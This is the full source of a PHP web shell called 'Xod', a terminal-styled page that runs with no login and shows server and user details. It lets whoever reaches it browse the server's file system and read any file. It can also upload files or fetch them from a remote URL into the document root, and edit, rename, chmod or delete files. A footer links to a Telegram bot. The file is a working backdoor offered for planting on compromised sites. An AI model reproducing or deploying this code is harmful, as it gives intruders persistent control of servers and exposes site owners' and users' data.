<!DOCTYPE html>
<html lang="en">
<head>
    <meta charset="UTF-8">
    <meta name="viewport" content="width=device-width, initial-scale=1.0">

    <link rel="icon" type="image/jpeg" href="https://i.hizliresim.com/czkuiplsb.jpg">
    <link rel="apple-touch-icon" href="https://i.hizliresim.com/czkuiplsb.jpg">

    <title>Xod</title>
    <link href="https://fonts.googleapis.com/css2?family=JetBrains+Mono:wght@400;500&display=swap" rel="stylesheet">
    <style>
        :root {
            --bg-void: #030604;
            --bg-panel: #070d09;
            --bg-surface: #0b140e;
            --bg-hover: #102016;

            --border-dim: #163320;
            --border-bright: #00ff66;

            --neon: #00ff66;
            --neon-dim: #00b347;
            --neon-glow: rgba(0, 255, 102, 0.25);

            --text-main: #a8e6bc;
            --text-muted: #4b7a5b;
            --amber: #ffb000;
            --cyan: #00e5ff;
            --crimson: #ff2a55;
            --crimson-glow: rgba(255, 42, 85, 0.25);

            --font-mono: 'JetBrains Mono', 'Fira Code', ui-monospace, SFMono-Regular, Menlo, Consolas, monospace;
        }

        * {
            margin: 0;
            padding: 0;
            box-sizing: border-box;
        }

        body {
            font-family: var(--font-mono);
            background-color: var(--bg-void);
            background-image:
                linear-gradient(rgba(0, 255, 102, 0.03) 1px, transparent 1px),
                linear-gradient(90deg, rgba(0, 255, 102, 0.03) 1px, transparent 1px);
            background-size: 28px 28px;
            color: var(--text-main);
            line-height: 1.6;
            font-size: 13.5px;
            min-height: 100vh;
            padding: 24px 20px;
            position: relative;
            -webkit-font-smoothing: antialiased;
        }

        /* Subtle CRT scanline overlay */
        body::after {
            content: "";
            position: fixed;
            inset: 0;
            background: repeating-linear-gradient(
                0deg,
                rgba(0, 0, 0, 0.18) 0px,
                rgba(0, 0, 0, 0.18) 1px,
                transparent 1px,
                transparent 3px
            );
            pointer-events: none;
            z-index: 9999;
        }

        ::selection {
            background: var(--neon);
            color: var(--bg-void);
        }

        .container {
            max-width: 1040px;
            margin: 0 auto;
            position: relative;
            z-index: 1;
        }

        /* Header */
        .header {
            background: var(--bg-panel);
            border: 1px solid var(--border-dim);
            border-top: 2px solid var(--neon);
            border-radius: 2px;
            padding: 18px 20px;
            margin-bottom: 16px;
            box-shadow: 0 0 24px rgba(0, 255, 102, 0.06);
        }

        .title {
            font-size: 17px;
            font-weight: 700;
            color: var(--neon);
            text-transform: uppercase;
            letter-spacing: 0.08em;
            text-shadow: 0 0 10px var(--neon-glow);
            margin-bottom: 14px;
        }

        .title::before {
            content: ">_ ";
            color: var(--cyan);
        }

        .title::after {
            content: "█";
            margin-left: 6px;
            font-size: 14px;
            animation: blink 1.1s steps(2, start) infinite;
        }

        @keyframes blink {
            to { visibility: hidden; }
        }

        .system-info {
            display: grid;
            grid-template-columns: repeat(auto-fit, minmax(260px, 1fr));
            gap: 8px;
            font-size: 12px;
        }

        .info-line {
            background: rgba(0, 255, 102, 0.025);
            border: 1px solid var(--border-dim);
            border-left: 2px solid var(--neon-dim);
            padding: 6px 10px;
            display: flex;
            align-items: center;
        }

        .info-label {
            color: var(--text-muted);
            display: inline-block;
            width: 115px;
            flex-shrink: 0;
            text-transform: uppercase;
            font-size: 11px;
            letter-spacing: 0.05em;
        }

        .info-value {
            color: var(--amber);
            text-shadow: 0 0 6px rgba(255, 176, 0, 0.25);
            overflow: hidden;
            text-overflow: ellipsis;
            white-space: nowrap;
        }

        /* Breadcrumb */
        .breadcrumb {
            background: var(--bg-panel);
            border: 1px solid var(--border-dim);
            border-radius: 2px;
            padding: 10px 14px;
            margin-bottom: 16px;
            font-size: 13px;
            color: var(--text-muted);
        }

        .breadcrumb::before {
            content: "PWD:~$ ";
            color: var(--neon);
            font-weight: 700;
        }

        .breadcrumb a {
            color: var(--cyan);
            text-decoration: none;
            padding: 1px 4px;
            transition: all 0.15s ease;
        }

        .breadcrumb a:hover {
            background: rgba(0, 229, 255, 0.15);
            color: #ffffff;
            text-shadow: 0 0 8px rgba(0, 229, 255, 0.6);
        }

        /* Upload Section */
        .upload-section {
            background: var(--bg-panel);
            border: 1px solid var(--border-dim);
            border-radius: 2px;
            padding: 18px 20px;
            margin-bottom: 16px;
            box-shadow: 0 0 20px rgba(0, 0, 0, 0.5);
        }

        .section-title {
            font-size: 13px;
            font-weight: 700;
            text-transform: uppercase;
            letter-spacing: 0.08em;
            color: var(--neon);
            margin-bottom: 14px;
        }

        .section-title::before {
            content: "// ";
            color: var(--text-muted);
        }

        .form-row {
            margin-bottom: 12px;
        }

        .radio-group {
            display: flex;
            flex-wrap: wrap;
            gap: 20px;
            margin-bottom: 14px;
        }

        .radio-item {
            display: flex;
            align-items: center;
            gap: 8px;
            font-size: 12.5px;
            color: var(--text-main);
            cursor: pointer;
        }

        .radio-item input[type="radio"] {
            margin: 0;
            accent-color: var(--neon);
            cursor: pointer;
        }

        input[type="file"],
        input[type="text"],
        select,
        textarea {
            background: var(--bg-void);
            border: 1px solid var(--border-dim);
            border-radius: 2px;
            color: var(--neon);
            padding: 8px 12px;
            font-family: inherit;
            font-size: 13px;
            transition: border-color 0.15s ease, box-shadow 0.15s ease;
        }

        input[type="text"]::placeholder,
        textarea::placeholder {
            color: var(--text-muted);
        }

        input[type="file"] {
            padding: 6px 10px;
            color: var(--text-main);
        }

        input[type="file"]::file-selector-button {
            background: var(--bg-surface);
            color: var(--neon);
            border: 1px solid var(--neon-dim);
            border-radius: 2px;
            padding: 4px 10px;
            margin-right: 10px;
            font-family: inherit;
            font-size: 12px;
            text-transform: uppercase;
            cursor: pointer;
            transition: all 0.15s ease;
        }

        input[type="file"]::file-selector-button:hover {
            background: var(--neon);
            color: var(--bg-void);
        }

        input[type="file"]:focus,
        input[type="text"]:focus,
        select:focus,
        textarea:focus {
            outline: none;
            border-color: var(--neon);
            box-shadow: 0 0 10px var(--neon-glow);
        }

        /* Terminal Wireframe Buttons */
        .btn {
            background: transparent;
            border: 1px solid var(--border-dim);
            border-radius: 2px;
            color: var(--text-main);
            padding: 7px 14px;
            font-family: inherit;
            font-size: 12.5px;
            font-weight: 600;
            text-transform: uppercase;
            letter-spacing: 0.05em;
            cursor: pointer;
            transition: all 0.15s ease;
        }

        .btn:hover {
            background: var(--bg-hover);
            border-color: var(--neon);
            color: var(--neon);
            box-shadow: 0 0 10px var(--neon-glow);
        }

        .btn-primary {
            background: rgba(0, 255, 102, 0.1);
            border-color: var(--neon);
            color: var(--neon);
        }

        .btn-primary:hover {
            background: var(--neon);
            color: var(--bg-void);
            box-shadow: 0 0 14px var(--neon-glow);
        }

        .btn-danger {
            background: rgba(255, 42, 85, 0.1);
            border-color: var(--crimson);
            color: var(--crimson);
        }

        .btn-danger:hover {
            background: var(--crimson);
            color: #ffffff;
            box-shadow: 0 0 14px var(--crimson-glow);
        }

        .upload-row {
            display: flex;
            gap: 8px;
            align-items: stretch;
        }

        .upload-row input[type="file"],
        .upload-row input[type="text"] {
            flex: 1;
        }

        .upload-row input[type="text"]:last-of-type {
            max-width: 170px;
        }

        /* Messages */
        .message {
            padding: 12px 16px;
            border-radius: 2px;
            margin: 14px 0;
            font-size: 13px;
            font-weight: 600;
        }

        .message-success {
            background: rgba(0, 255, 102, 0.08);
            border: 1px solid var(--neon);
            border-left: 4px solid var(--neon);
            color: var(--neon);
        }

        .message-success::before {
            content: "[OK] ";
        }

        .message-error {
            background: rgba(255, 42, 85, 0.1);
            border: 1px solid var(--crimson);
            border-left: 4px solid var(--crimson);
            color: var(--crimson);
        }

        .message-error::before {
            content: "[ERR] ";
        }

        /* Table */
        .file-table {
            background: var(--bg-panel);
            border: 1px solid var(--border-dim);
            border-radius: 2px;
            overflow-x: auto;
            margin-bottom: 20px;
        }

        table {
            width: 100%;
            border-collapse: collapse;
        }

        th {
            background: var(--bg-surface);
            padding: 11px 14px;
            text-align: left;
            font-weight: 700;
            font-size: 11.5px;
            text-transform: uppercase;
            letter-spacing: 0.08em;
            color: var(--neon);
            border-bottom: 1px solid var(--border-dim);
        }

        td {
            padding: 8px 14px;
            border-bottom: 1px solid rgba(22, 51, 32, 0.6);
            font-size: 13px;
            vertical-align: middle;
        }

        tbody tr:hover {
            background: var(--bg-hover);
        }

        .file-link {
            color: var(--text-main);
            text-decoration: none;
            transition: all 0.15s ease;
        }

        .file-link:hover {
            color: var(--neon);
            text-shadow: 0 0 8px var(--neon-glow);
        }

        .dir-link {
            color: var(--cyan);
            font-weight: 600;
        }

        .dir-link:hover {
            color: #ffffff;
            text-shadow: 0 0 8px rgba(0, 229, 255, 0.6);
        }

        .size {
            color: var(--text-muted);
            text-align: right;
            font-variant-numeric: tabular-nums;
            white-space: nowrap;
        }

        .permissions {
            font-size: 12px;
            color: var(--text-muted);
            white-space: nowrap;
        }

        .writable {
            color: var(--neon);
            text-shadow: 0 0 6px var(--neon-glow);
        }

        .readonly {
            color: var(--crimson);
        }

        /* Action Form */
        .action-form {
            display: flex;
            gap: 6px;
            align-items: center;
        }

        .action-form select {
            font-size: 12px;
            padding: 4px 8px;
            min-width: 85px;
        }

        .action-form .btn {
            padding: 4px 10px;
            font-size: 11.5px;
        }

        /* Edit Form */
        .edit-form {
            background: var(--bg-panel);
            border: 1px solid var(--border-dim);
            border-top: 2px solid var(--amber);
            border-radius: 2px;
            padding: 18px 20px;
            margin: 16px 0;
        }

        .edit-form textarea {
            width: 100%;
            min-height: 420px;
            resize: vertical;
            line-height: 1.5;
            color: var(--text-main);
        }

        .edit-form .form-row {
            margin-top: 12px;
            margin-bottom: 0;
            display: flex;
            gap: 8px;
        }

        /* File Preview */
        .file-preview {
            background: var(--bg-panel);
            border: 1px solid var(--border-dim);
            border-radius: 2px;
            padding: 18px 20px;
            margin: 16px 0;
        }

        .file-preview pre {
            background: var(--bg-void);
            border: 1px solid var(--border-dim);
            border-radius: 2px;
            padding: 16px;
            overflow-x: auto;
            font-size: 12.5px;
            line-height: 1.5;
            color: var(--text-main);
        }

        /* Footer */
        .footer {
            text-align: center;
            margin-top: 36px;
            padding: 20px;
        }

        .bot-link {
            display: inline-flex;
            align-items: center;
            gap: 8px;
            background: transparent;
            border: 1px solid var(--cyan);
            color: var(--cyan);
            text-decoration: none;
            padding: 10px 22px;
            border-radius: 2px;
            font-size: 13px;
            font-weight: 700;
            text-transform: uppercase;
            letter-spacing: 0.08em;
            transition: all 0.2s ease;
        }

        .bot-link:hover {
            background: var(--cyan);
            color: var(--bg-void);
            box-shadow: 0 0 18px rgba(0, 229, 255, 0.45);
        }

        /* Scrollbars */
        ::-webkit-scrollbar {
            width: 8px;
            height: 8px;
        }

        ::-webkit-scrollbar-track {
            background: var(--bg-void);
        }

        ::-webkit-scrollbar-thumb {
            background: var(--border-dim);
        }

        ::-webkit-scrollbar-thumb:hover {
            background: var(--neon-dim);
        }

        /* Responsive */
        @media (max-width: 768px) {
            body { padding: 12px; }
            .container { padding: 0; }
            .system-info { grid-template-columns: 1fr; }
            .upload-row { flex-direction: column; }
            .upload-row input[type="text"]:last-of-type { max-width: none; }
            table { font-size: 12px; }
            th, td { padding: 7px 9px; }
        }
    </style>
</head>
<body>
    <div class="container">
        <div class="header">
            <div class="title">Xod</div>
            
            <?php
            set_time_limit(0);
            error_reporting(0);

            $disfunc = @ini_get("disable_functions");
            if (empty($disfunc)) {
                $disf = "<span class='writable'>NONE</span>";
            } else {
                $disf = "<span class='readonly'>".$disfunc."</span>";
            }

            function author() {
                echo '<div class="footer">
                        <a href="https://t.me/xod_chat_bot" class="bot-link" target="_blank">
                            <span>@xod_chat_bot</span>
                        </a>
                      </div>';
                exit();
            }

            function cekdir() {
                if (isset($_GET['path'])) {
                    $lokasi = $_GET['path'];
                } else {
                    $lokasi = getcwd();
                }
                if (is_writable($lokasi)) {
                    return "<span class='writable'>writable</span>";
                } else {
                    return "<span class='readonly'>readonly</span>";
                }
            }

            function cekroot() {
                if (is_writable($_SERVER['DOCUMENT_ROOT'])) {
                    return "<span class='writable'>writable</span>";
                } else {
                    return "<span class='readonly'>readonly</span>";
                }
            }

            function xrmdir($dir) {
                $items = scandir($dir);
                foreach ($items as $item) {
                    if ($item === '.' || $item === '..') {
                        continue;
                    }
                    $path = $dir.'/'.$item;
                    if (is_dir($path)) {
                        xrmdir($path);
                    } else {
                        unlink($path);
                    }
                }
                rmdir($dir);
            }

            function green($text) {
                echo "<div class='message message-success'>".$text."</div>";
            }

            function red($text) {
                echo "<div class='message message-error'>".$text."</div>";
            }
            ?>

            <div class="system-info">
                <div class="info-line">
                    <span class="info-label">Server:</span>
                    <span class="info-value"><?php echo $_SERVER['SERVER_SOFTWARE']; ?></span>
                </div>
                <div class="info-line">
                    <span class="info-label">System:</span>
                    <span class="info-value"><?php echo php_uname(); ?></span>
                </div>
                <div class="info-line">
                    <span class="info-label">User:</span>
                    <span class="info-value"><?php echo @get_current_user()." (".@getmyuid().")"; ?></span>
                </div>
                <div class="info-line">
                    <span class="info-label">PHP:</span>
                    <span class="info-value"><?php echo @phpversion(); ?></span>
                </div>
                <div class="info-line" style="grid-column: 1 / -1;">
                    <span class="info-label">Disabled:</span>
                    <span class="info-value"><?php echo $disf; ?></span>
                </div>
            </div>
        </div>

        <div class="breadcrumb">
            <?php
            foreach($_POST as $key => $value){
                $_POST[$key] = stripslashes($value);
            }

            if(isset($_GET['path'])){
                $lokasi = $_GET['path'];
                $lokdua = $_GET['path'];
            } else {
                $lokasi = getcwd();
                $lokdua = getcwd();
            }

            $lokasi = str_replace('\\','/',$lokasi);
            $lokasis = explode('/',$lokasi);
            $lokasinya = @scandir($lokasi);

            echo "$ pwd: ";
            foreach($lokasis as $id => $lok){
                if($lok == '' && $id == 0){
                    $a = true;
                    echo '<a href="?path=/">/</a>';
                    continue;
                }
                if($lok == '') continue;
                echo '<a href="?path=';
                for($i=0;$i<=$id;$i++){
                    echo "$lokasis[$i]";
                    if($i != $id) echo "/";
                } 
                echo '">'.$lok.'</a>/';
            }
            ?>
        </div>
        <div class="upload-section">
            <div class="section-title">Upload Files</div>

            <?php
            if (isset($_POST['upwkwk'])) {
                if (isset($_POST['berkasnya'])) {
                    if ($_POST['dirnya'] == "2") {
                        $lokasi = $_SERVER['DOCUMENT_ROOT'];
                    }
                    $data = @file_put_contents($lokasi."/".$_FILES['berkas']['name'], @file_get_contents($_FILES['berkas']['tmp_name']));
                    if (file_exists($lokasi."/".$_FILES['berkas']['name'])) {
                        green("File uploaded: ".$lokasi."/".$_FILES['berkas']['name']);
                    } else {
                        red("Upload failed");
                    }
                } elseif (isset($_POST['linknya'])) {
                    if (empty($_POST['namalink'])) {
                        red("Filename cannot be empty");
                    } else {
                        if ($_POST['dirnya'] == "2") {
                            $lokasi = $_SERVER['DOCUMENT_ROOT'];
                        }
                        $data = @file_put_contents($lokasi."/".$_POST['namalink'], @file_get_contents($_POST['darilink']));
                        if (file_exists($lokasi."/".$_POST['namalink'])) {
                            green("File uploaded: ".$lokasi."/".$_POST['namalink']);
                        } else {
                            red("Upload failed");
                        }
                    }
                }
            }
            ?>

            <form enctype="multipart/form-data" method="post">
                <div class="form-row">
                    <div class="radio-group">
                        <label class="radio-item">
                            <input type="radio" value="1" name="dirnya" checked>
                            <span>current [<?php echo cekdir(); ?>]</span>
                        </label>
                        <label class="radio-item">
                            <input type="radio" value="2" name="dirnya">
                            <span>docroot [<?php echo cekroot(); ?>]</span>
                        </label>
                    </div>
                </div>

                <input type="hidden" name="upwkwk" value="aplod">
                
                <div class="form-row">
                    <div class="upload-row">
                        <input type="file" name="berkas">
                        <button type="submit" name="berkasnya" class="btn btn-primary">Upload</button>
                    </div>
                </div>

                <div class="form-row">
                    <div class="upload-row">
                        <input type="text" name="darilink" placeholder="https://example.com/file.txt">
                        <input type="text" name="namalink" placeholder="filename">
                        <button type="submit" name="linknya" class="btn btn-primary">Fetch</button>
                    </div>
                </div>
            </form>
        </div>

        <?php
        if (isset($_GET['fileloc'])) {
            echo "<div class='file-preview'>";
            echo "<div class='section-title'>File: ".$_GET['fileloc']."</div>";
            echo "<pre>".htmlspecialchars(file_get_contents($_GET['fileloc']))."</pre>";
            echo "</div>";
            author();
        } elseif (isset($_GET['pilihan']) && $_POST['pilih'] == "hapus") {
            if (is_dir($_POST['path'])) {
                xrmdir($_POST['path']);
                if (file_exists($_POST['path'])) {
                    red("Failed to delete directory");
                } else {
                    green("Directory deleted");
                }
            } elseif (is_file($_POST['path'])) {
                @unlink($_POST['path']);
                if (file_exists($_POST['path'])) {
                    red("Failed to delete file");
                } else {
                    green("File deleted");
                }
            }
        } elseif (isset($_GET['pilihan']) && $_POST['pilih'] == "ubahmod") {
            echo "<div class='edit-form'>";
            echo "<div class='section-title'>chmod ".$_POST['path']."</div>";
            echo '<form method="post">
            <div class="form-row">
                <input name="perm" type="text" size="4" value="'.substr(sprintf('%o', fileperms($_POST['path'])), -4).'" placeholder="0644" />
                <input type="hidden" name="path" value="'.$_POST['path'].'">
                <input type="hidden" name="pilih" value="ubahmod">
                <button type="submit" name="chm0d" class="btn btn-primary">Apply</button>
            </div>
            </form>';
            if (isset($_POST['chm0d'])) {
                $cm = @chmod($_POST['path'], $_POST['perm']);
                if ($cm == true) {
                    green("Permission changed");
                } else {
                    red("Permission change failed");
                }
            }
            echo "</div>";
        } elseif (isset($_GET['pilihan']) && $_POST['pilih'] == "gantinama") {
            if (isset($_POST['gantin'])) {
                $ren = @rename($_POST['path'], $_POST['newname']);
                if ($ren == true) {
                    green("Renamed successfully");
                } else {
                    red("Rename failed");
                }
            }
            if (empty($_POST['name'])) {
                $namaawal = $_POST['newname'];
            } else {
                $namawal = $_POST['name'];
            }
            echo "<div class='edit-form'>";
            echo "<div class='section-title'>mv ".$_POST['path']."</div>";
            echo '<form method="post">
            <div class="form-row">
                <input name="newname" type="text" value="'.$namaawal.'" placeholder="new name" />
                <input type="hidden" name="path" value="'.$_POST['path'].'">
                <input type="hidden" name="pilih" value="gantinama">
                <button type="submit" name="gantin" class="btn btn-primary">Rename</button>
            </div>
            </form>';
            echo "</div>";
        } elseif (isset($_GET['pilihan']) && $_POST['pilih'] == "edit") {
            if (isset($_POST['gasedit'])) {
                $edit = @file_put_contents($_POST['path'], $_POST['src']);
                if ($edit == true) {
                    green("File saved");
                } else {
                    red("Save failed");
                }
            }
            echo "<div class='edit-form'>";
            echo "<div class='section-title'>nano ".$_POST['path']."</div>";
            echo '<form method="post">
            <textarea name="src">'.htmlspecialchars(file_get_contents($_POST['path'])).'</textarea>
            <div class="form-row">
                <input type="hidden" name="path" value="'.$_POST['path'].'">
                <input type="hidden" name="pilih" value="edit">
                <button type="submit" name="gasedit" class="btn btn-primary">Save</button>
            </div>
            </form>';
            echo "</div>";
        }
        ?>
        <div class="file-table">
            <table>
                <thead>
                    <tr>
                        <th>Name</th>
                        <th style="width: 80px;">Size</th>
                        <th style="width: 100px;">Permissions</th>
                        <th style="width: 120px;">Actions</th>
                    </tr>
                </thead>
                <tbody>
                    <?php
                    foreach($lokasinya as $dir){
                        if(!is_dir($lokasi."/".$dir) || $dir == '.' || $dir == '..') continue;
                        echo "<tr>
                        <td>
                            <a href=\"?path=".$lokasi."/".$dir."\" class='file-link dir-link'>
                                📁 ".$dir."
                            </a>
                        </td>
                        <td class='size'>--</td>
                        <td class='permissions ";
                        if(is_writable($lokasi."/".$dir)) echo 'writable';
                        elseif(!is_readable($lokasi."/".$dir)) echo 'readonly';
                        echo "'>".statusnya($lokasi."/".$dir)."</td>
                        <td>
                            <form method='POST' action='?pilihan&path=$lokasi' class='action-form'>
                                <select name='pilih'>
                                    <option value=''>--</option>
                                    <option value='hapus'>rm</option>
                                    <option value='ubahmod'>chmod</option>
                                    <option value='gantinama'>mv</option>
                                </select>
                                <input type='hidden' name='type' value='dir'>
                                <input type='hidden' name='name' value='$dir'>
                                <input type='hidden' name='path' value='$lokasi/$dir'>
                                <button type='submit' class='btn'>go</button>
                            </form>
                        </td>
                        </tr>";
                    }

                    foreach($lokasinya as $file) {
                        if(!is_file("$lokasi/$file")) continue;
                        $size = filesize("$lokasi/$file")/1024;
                        $size = round($size,3);
                        if($size >= 1024){
                            $size = round($size/1024,2).'M';
                        } else {
                            $size = $size.'K';
                        }

                        echo "<tr>
                        <td>
                            <a href=\"?fileloc=$lokasi/$file&path=$lokasi\" class='file-link'>
                                📄 $file
                            </a>
                        </td>
                        <td class='size'>".$size."</td>
                        <td class='permissions ";
                        if(is_writable("$lokasi/$file")) echo 'writable';
                        elseif(!is_readable("$lokasi/$file")) echo 'readonly';
                        echo "'>".statusnya("$lokasi/$file")."</td>
                        <td>
                            <form method='post' action='?pilihan&path=$lokasi' class='action-form'>
                                <select name='pilih'>
                                    <option value=''>--</option>
                                    <option value='hapus'>rm</option>
                                    <option value='ubahmod'>chmod</option>
                                    <option value='gantinama'>mv</option>
                                    <option value='edit'>nano</option>
                                </select>
                                <input type='hidden' name='type' value='file'>
                                <input type='hidden' name='name' value='$file'>
                                <input type='hidden' name='path' value='$lokasi/$file'>
                                <button type='submit' class='btn'>go</button>
                            </form>
                        </td>
                        </tr>";
                    }
                    ?>
                </tbody>
            </table>
        </div>

        <?php
        author();

        function statusnya($file){
            $statusnya = fileperms($file);

            if (($statusnya & 0xC000) == 0xC000) {
                $ingfo = 's';
            } elseif (($statusnya & 0xA000) == 0xA000) {
                $ingfo = 'l';
            } elseif (($statusnya & 0x8000) == 0x8000) {
                $ingfo = '-';
            } elseif (($statusnya & 0x6000) == 0x6000) {
                $ingfo = 'b';
            } elseif (($statusnya & 0x4000) == 0x4000) {
                $ingfo = 'd';
            } elseif (($statusnya & 0x2000) == 0x2000) {
                $ingfo = 'c';
            } elseif (($statusnya & 0x1000) == 0x1000) {
                $ingfo = 'p';
            } else {
                $ingfo = 'u';
            }

            $ingfo .= (($statusnya & 0x0100) ? 'r' : '-');
            $ingfo .= (($statusnya & 0x0080) ? 'w' : '-');
            $ingfo .= (($statusnya & 0x0040) ?
                (($statusnya & 0x0800) ? 's' : 'x' ) :
                (($statusnya & 0x0800) ? 'S' : '-'));

            $ingfo .= (($statusnya & 0x0020) ? 'r' : '-');
            $ingfo .= (($statusnya & 0x0010) ? 'w' : '-');
            $ingfo .= (($statusnya & 0x0008) ?
                (($statusnya & 0x0400) ? 's' : 'x' ) :
                (($statusnya & 0x0400) ? 'S' : '-'));

            $ingfo .= (($statusnya & 0x0004) ? 'r' : '-');
            $ingfo .= (($statusnya & 0x0002) ? 'w' : '-');
            $ingfo .= (($statusnya & 0x0001) ?
                (($statusnya & 0x0200) ? 't' : 'x' ) :
                (($statusnya & 0x0200) ? 'T' : '-'));

            return $ingfo;
        }
        ?>
    </div>
</body>
</html>
